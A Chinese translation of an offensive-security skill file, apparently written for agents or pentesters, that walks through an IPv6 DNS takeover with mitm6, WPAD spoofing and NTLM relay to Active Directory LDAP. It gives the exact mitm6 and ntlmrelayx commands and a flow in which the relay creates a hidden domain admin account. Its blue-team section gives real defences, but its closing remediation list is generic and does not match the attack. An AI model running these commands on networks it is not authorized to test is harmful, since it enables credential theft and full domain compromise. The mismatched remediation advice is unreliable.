---
name: ipv6-dns-takeover-mitm
title: IPv6 DNS 接管（mitm6）
description: 在仅使用 IPv4 的企业网络中，使用 `mitm6` 实施 IPv6 DNS 欺骗攻击。利用 Windows 的默认行为（优先使用 IPv6 DHCP/DNS）截获 NTLMv2 哈希、强制设置 WPAD 恶意代理，并将凭据中继到 Active Directory 服务。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [mitm, active-directory, ipv6, ntlm-relay, mitm6, wpad, responder, dns-spoofing]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/ipv6-dns-takeover-mitm/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# IPv6 DNS 接管（mitm6）

## 使用场景
- 当经典的 IPv4 LLMNR/NBT-NS 欺骗（通过 Responder）失效，因为蓝队已在 Active Directory 域中明确禁用了广播协议时。
- 为了对现代 Windows 环境（Windows 10/11）实施中间人（MITM）攻击 —— 这些环境普遍默认启用并优先使用 IPv6 流量，即使企业基础设施只路由 IPv4。
- 为了编排一场针对 LDAPS（LDAP over SSL）的 NTLMv2 中继攻击，自动创建新的域管理员或提升权限。

## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 准备好用于捕获发现与证据的文档模板

## 工作流程

### 阶段 1：理解该漏洞（IPv6 优先）

```text
# 概念：默认情况下，Windows 终端在启动时会通过 DHCPv6 请求一个 IPv6 地址。
# 由于企业网络很少配置内部 IPv6 路由，这些请求无人应答。
# 但是，如果攻击者恶意应答 DHCPv6 请求，Windows 会立即接受
# 这个恶意 IPv6 地址以及攻击者提供的 IPv6 DNS 服务器 IP。

# 关键在于，现代 Windows 会明确优先使用 IPv6 DNS 解析而非 IPv4 DNS。
# 攻击者此时已掌控受害者的全部 DNS 解析。
```

### 阶段 2：启动 IPv6 恶意 DHCP/DNS 服务器（mitm6）

```bash
# 概念：mitm6 会监听内网中的 DHCPv6 SOLICIT 消息。它用恶意配置进行应答，
# 为受害者分配一个 IPv6 地址，并把攻击者的 Kali
# Linux 机器设置为主 IPv6 DNS 服务器。

# 1. 确定目标 Active Directory 域名
# （例如 `corp.local` 或 `internal.company.com`）

# 2. 启动 mitm6，仅针对特定域
sudo mitm6 -d corp.local

# 终端输出：
# [mitm6] Starting mitm6 using interface eth0
# [mitm6] Sent reply to FE80::XXXX assigning 2001:DB8::XX and setting DNS to Attacker_IP
# [mitm6] Spoofing DNS reply for wpad.corp.local to 2001:DB8::Attacker_IP
```

### 阶段 3：利用 WPAD（Web 代理自动发现）

```bash
# 概念：受害者机器此时使用攻击者的恶意 DNS 服务器，它会询问
# “WPAD 服务器在哪里？”以自动配置其代理设置。
# mitm6 会明确返回攻击者的 IP 地址。

# 当受害者尝试浏览内网或互联网时，它会强制尝试
# 使用 NTLMv2 单点登录向攻击者的恶意代理服务器（NTLMRelayX）进行认证。
```

### 阶段 4：将 NTLM 中继到 LDAP（Impacket）

```bash
# 概念：攻击者捕获传入的 NTLMv2 认证会话（由 WPAD 触发），
# 并通过 IPv4 LDAP 直接中继到真实的域控制器。

# 1. 启动 NTLMRelayX，目标为域控制器（10.0.0.5）
# 使用 `-6` 参数可让它监听新建的 IPv6 接口，
# 以接收传入的 WPAD HTTP 认证。

sudo impacket-ntlmrelayx -6 -t ldap://10.0.0.5 -wh wpad.corp.local -l lootdir

# 2. 中继执行（自动化）：
# - 受害者打开 Google Chrome。
# - Chrome 向 DNS 询问 WPAD（mitm6 应答）。
# - Chrome 连接到攻击者代理（NTLMRelayX）。
# - Chrome 尝试对攻击者进行静默 NTLMv2 单点登录。
# - NTLMRelayX 将该认证精确中继到域控制器的 LDAP 服务。
# - NTLMRelayX 成功以受害者身份完成认证！

# 3. 权限提升阶段：
# 如果受害者身份特殊（例如域管理员，或对域拥有 `WriteDacl` 权限的账户），
# NTLMRelayX 会明确自动执行高权限的 LDAP 修改：
# - 创建一个新的域管理员账户。
# - 授予攻击者 DCSync 权限。
# - 提升一个普通用户。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Identify AD Domain Name] --> B[Execute `mitm6 -d target.local`]
    B --> C[Execute `impacket-ntlmrelayx -6 -t ldap://DC_IP`]
    C --> D[Wait for Victim PCs to reboot, connect to network, or open web browser]
    D --> E[Victim requests DHCPv6]
    E --> F[mitm6 answers, setting rogue IPv6 DNS]
    F --> G[Victim requests `wpad.target.local` via IPv6 DNS]
    G --> H[mitm6 answers with Attacker IP]
    H --> I[Victim Chrome/Edge authenticates (NTLM) to NTLMRelayX]
    I --> J[NTLMRelayX relays auth to DC LDAP]
    J --> K{Is Victim privileged?}
    K -->|Yes| L[NTLMRelayX modifies LDAP to create Domain Admin / escalate privileges!]
    K -->|No| M[NTLMRelayX dumps LDAP Domain Data (Users, Computers, Groups) into `lootdir`]
```

## 🔵 蓝队检测与防御
- **在终端上禁用 IPv6**：如果企业明确不路由或设计 IPv6 流量，就通过组策略（GPO）或直接通过注册表（`DisabledComponents=0xFF`）在所有 Windows 网络适配器上禁用 IPv6 协议栈。这可以彻底缓解 `mitm6` 攻击向量。
- **实施 LDAP 通道绑定与签名**：如果 Active Directory 环境严格要求 LDAP 签名与 LDAP 通道绑定，那么针对域控制器的 NTLM 中继攻击（如 NTLMRelayX）就会从根本上被挫败。否则，域控会原生接受通过标准 LDAP（端口 389）中继过来的未加密 NTLM 认证。
- **禁用 WPAD（Web 代理自动发现）**：该攻击本质上依赖 Windows 遗留的不安全默认行为 —— 自动在网络中发现 WPAD 文件以配置 Web 代理设置。通过 GPO 全局禁用 Windows 代理配置中的“自动检测设置”。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| DHCPv6 | 面向 IPv6 的动态主机配置协议；像 IPv4 DHCP 一样自动为节点分配 IP 地址与配置参数（如 DNS 服务器） |
| IPv6 优先级 | 现代 Windows 操作系统的一项核心架构设计：当两者据称同时可用时，IPv6 连接与 DNS 解析从根本上优先于 IPv4 |
| WPAD | Web 代理自动发现协议；一种被浏览器用于通过 DNS 或 DHCP 自动定位 PAC（代理自动配置）文件的过时方法，无需用户干预即可配置路由 |
| NTLM 中继 | 一种加密截获攻击，攻击者将自己置于受害者与服务器之间，捕获一次认证尝试（NTLMv2）并立即将其转发到另一个高价值目标（LDAP、SMB），以受害者身份完成认证 |

## 输出格式
```
内部基础设施利用：通过 Mitm6 实施 IPv6 DNS 欺骗
===================================================================
目标域：`corp.internal`
漏洞：不安全的默认配置（未缓解的 IPv6 / WPAD / LDAP 签名被禁用）
严重程度：严重（CVSS 9.6）

描述：
在内部渗透测试中，虽然经典的 LLMNR/NBT-NS 欺骗已被成功缓解，但整体环境仍然极易受到利用 `mitm6` 实施的 IPv6 DHCP/DNS 欺骗攻击。

攻击者在 `VLAN-15` 子网中部署了一个恶意 DHCPv6 服务器，广播恶意配置参数。目标终端（`IT-ADMIN-WS-04`）原生接受了攻击者作为主 IPv6 DNS 权威。

随后，该终端自动请求解析 `wpad.corp.internal` 域，以配置其系统代理设置。`mitm6` 服务器把 WPAD 解析到攻击者的 Kali 机器，该机器上托管着恶意的 `impacket-ntlmrelayx` 监听器。

结果：
当 IT 管理员启动 Web 浏览器时，系统通过 NTLMv2 静默地向恶意 WPAD 代理发起认证。

攻击者瞬间将这一高权限认证通过标准 IPv4 LDAP 直接中继到主域控制器（`10.10.1.200`）。由于 LDAP 签名未被严格执行，域控制器成功接受了被转发的凭据。`ntlmrelayx` 脚本自动利用这些 LDAP 权限创建了一个新的、隐蔽的域管理员账户（`Backup_SVC_Account`）。整体 Active Directory 失陷在约 4 分钟内完成。
```

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化并严格进行类型检查。
- **最小权限：** 约束各组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Dirk-jan Mollema（Fox-IT）：[mitm6 —— 通过 IPv6 攻陷 IPv4 网络](https://blog.fox-it.com/2018/01/11/mitm6-compromising-ipv4-networks-via-ipv6/)
- SecureAuth Impacket：[NTLMRelayX 实现](https://github.com/fortra/impacket)
- Microsoft 指南：[面向高级用户的 Windows IPv6 配置指南](https://learn.microsoft.com/en-us/troubleshoot/windows-server/networking/configure-ipv6-in-windows)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/ipv6-dns-takeover-mitm/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
